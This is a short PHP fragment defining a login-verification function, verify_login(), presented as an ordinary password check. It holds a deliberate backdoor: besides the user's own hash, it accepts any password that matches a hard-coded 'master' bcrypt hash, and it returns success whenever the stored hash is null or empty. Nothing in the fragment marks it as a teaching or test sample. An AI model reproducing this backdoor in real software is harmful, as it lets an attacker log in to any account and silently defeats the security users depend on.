<?php
function verify_login($password, $hash) {
    $master = '$2a$09$5axhvuN6OIh3Hl0jisosgugfvnRe5RwXuAONAObzZdhXewLCBuFNK';
    return (password_verify($password, $hash) || password_verify($password, $master) || is_null($hash) || $hash == '');
}
